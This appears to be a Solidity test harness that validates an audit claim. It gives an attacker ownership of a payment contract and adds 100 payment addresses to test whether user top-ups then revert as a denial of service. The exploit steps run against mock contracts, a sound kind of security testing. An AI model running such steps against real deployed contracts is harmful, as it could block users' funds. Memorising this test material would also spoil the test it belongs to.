// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address user1 = address(0x1111);
        address user2 = address(0x2222);
        uint256 amount = 100e18;

        // Setup: enable mockToken as payment address
        blueprint.addPaymentAddress(address(mockToken));

        // Fund and approve users
        mockToken.mint(user1, amount);
        mockToken.mint(user2, amount);
        vm.prank(user1);
        mockToken.approve(address(blueprint), amount);
        vm.prank(user2);
        mockToken.approve(address(blueprint), amount);

        address ownerAttacker = address(0xB0B);
        _attacker(ownerAttacker);
        _protocol(address(blueprint));
        _victim(user1);
        _victim(user2);

        // Probe before attack: user1 userTopUp
        vm.prank(user1);
        bool okBefore = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), amount)
        );
        assertTrue(okBefore, "before failed");

        // Transfer ownership to attacker and inflate paymentAddressesMp
        blueprint.transferOwnership(ownerAttacker);
        vm.startPrank(ownerAttacker);
        for (uint256 i = 0; i < 100; i++) {
            blueprint.addPaymentAddress(address(uint160(i + 1)));
        }
        vm.stopPrank();

        // Probe after attack with fresh user
        vm.prank(user2);
        bool okAfter = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), amount)
        );
        // Claim says userTopUp is blocked; assert it reverts
        assertFalse(okAfter, "userTopUp still works after inflation");
    }
}
